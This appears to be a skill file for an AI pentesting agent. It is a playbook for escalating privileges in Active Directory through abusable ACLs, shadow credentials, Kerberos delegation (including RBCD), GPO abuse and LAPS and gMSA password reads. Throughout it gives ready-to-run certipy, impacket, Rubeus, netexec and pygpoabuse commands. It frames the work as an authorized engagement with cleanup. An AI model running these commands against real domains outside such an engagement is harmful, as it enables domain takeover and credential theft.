---
name: ad-acl-delegation-abuse
description: Escalate inside the domain with the rights you already hold — abusable ACLs (GenericAll, GenericWrite, WriteDacl, WriteOwner, AddMember, ForceChangePassword, AllExtendedRights), shadow credentials, unconstrained/constrained/resource-based Kerberos delegation with S4U2Self and S4U2Proxy, GPO abuse, LAPS and gMSA password reads, DACL abuse on OUs and the domain head, and SCCM/Exchange privilege paths. Use after BloodHound shows an edge from an identity you control.
---

# ACL, delegation and GPO abuse

Read `ad-engagement-contract`. Nearly everything here **WRITES to AD** — record the prior value, authorize, revert, and put it on the cleanup ledger.

## 1. ACL edges and what each one buys

| Edge over a **user** | Exploit |
|---|---|
| `ForceChangePassword` | `net rpc password <victim> -U 'corp.local/you%pass' -S <dc>` (destructive to the user — prefer shadow creds) |
| `GenericAll` / `GenericWrite` | shadow credentials (preferred, reversible), targeted Kerberoast (add SPN), or set `DONT_REQ_PREAUTH` for AS-REP |
| `WriteDacl` / `WriteOwner` | grant yourself `GenericAll` first, then the above |

```bash
# shadow credentials — reversible, no password change, needs 2016+ DC and PKINIT
certipy shadow auto -u you@corp.local -p '<pass>' -account victim
pywhisker.py -d corp.local -u you -p '<pass>' --target victim --action add
# clean up
certipy shadow auto ... -action clear   /   pywhisker --action remove --device-id <id>
```

| Edge over a **group** | Exploit |
|---|---|
| `AddMember` / `GenericAll` | add yourself, use it, **remove yourself**: `net rpc group addmem 'Domain Admins' you -U ... -S <dc>` |

| Edge over a **computer** | Exploit |
|---|---|
| `GenericAll`/`GenericWrite` | RBCD (write `msDS-AllowedToActOnBehalfOfOtherIdentity`) or shadow credentials |

| Edge over the **domain object** | Exploit |
|---|---|
| `DCSync` rights (`DS-Replication-Get-Changes*`) | `ad-domain-dominance` |
| `WriteDacl` on the domain head | grant DCSync to yourself |

## 2. Kerberos delegation

**Unconstrained (`TRUSTED_FOR_DELEGATION`)** — any authentication to that host leaves a usable TGT in its memory.
```bash
# own the host, then capture
Rubeus.exe monitor /interval:5 /filteruser:DC01$
# coerce a DC to authenticate to it (see ad-coercion-relay) -> DC TGT -> DCSync
```

**Constrained (`msDS-AllowedToDelegateTo`)** — S4U2Self + S4U2Proxy to the listed SPNs; the service part of the SPN can be swapped (cifs/host/ldap), which widens it far beyond intent.
```bash
impacket-getST -spn cifs/fs01.corp.local -impersonate Administrator 'corp.local/svc_web:<pass>'
```
With protocol transition (`TRUSTED_TO_AUTH_FOR_DELEGATION`) no prior user authentication is needed at all.

**Resource-based (RBCD)** — write on the *target* computer:
```bash
impacket-addcomputer -computer-name 'NSPLT01$' -computer-pass 'P@ss' -dc-ip <dc> 'corp.local/you:<pass>'
impacket-rbcd -delegate-from 'NSPLT01$' -delegate-to 'VICTIM$' -action write 'corp.local/you:<pass>'
impacket-getST -spn cifs/victim.corp.local -impersonate Administrator 'corp.local/NSPLT01$:P@ss'
impacket-rbcd ... -action remove      # ALWAYS clean up
```

Accounts in **Protected Users** or flagged *sensitive and cannot be delegated* are not impersonable — note that as working mitigation when it blocks you.

## 3. GPO abuse (STATE-CHANGING, high blast radius)

```bash
netexec ldap <dc> -u you -p '<pass>' -M gpo_privesc        # who can edit which GPO
pygpoabuse.py corp.local/you:'<pass>' -gpo-id <GUID> -command '<cmd>' -taskname 'Update'
SharpGPOAbuse.exe --AddComputerTask --GPOName "Workstations" ...
```
A GPO applies to every object in the linked OU — in production prefer proving *write access to the GPO* (the ACL receipt) over actually pushing a task. If you must, scope it to a single test host and delete the task.

## 4. LAPS and gMSA reads (BENIGN read, huge impact)

```bash
netexec ldap <dc> -u you -p '<pass>' -M laps              # ms-Mcs-AdmPwd / msLAPS-Password
netexec ldap <dc> -u you -p '<pass>' --gmsa               # msDS-ManagedPassword -> NT hash
bloodyAD -d corp.local -u you -p '<pass>' --host <dc> get object <host>$ --attr ms-Mcs-AdmPwd
```
Each read is a local-admin password or a service identity. Report *who else* can read it — that ACL is the real finding.

## 5. Other privilege paths worth checking

- **SCCM/MECM**: site server takeover, NAA credentials, client push authentication (`sccmhunter`).
- **Exchange**: historic `Exchange Windows Permissions` WriteDacl on the domain (PrivExchange class).
- **DNSAdmins**: historically a DLL load on the DC (`dnscmd /config /serverlevelplugindll`) — verify before using, it restarts the DNS service (**DESTRUCTIVE**).
- **Backup Operators / SeBackupPrivilege**: read NTDS.dit and SYSTEM offline.
- **Pre-created computer / unused `ms-DS-MachineAccountQuota`**.
- **OU DACLs**: write on an OU inherits onto every object under it.

## 6. Findings and artifacts

The finding is the *misconfigured right*, not just the technique. State: principal → right → object → what it yields. Artifacts: "domain user", "domain admin", "local admin on <host>" via LAPS, "TGT for Administrator" via S4U. Always record the cleanup. `chains_from` the BloodHound/recon finding that revealed the edge.
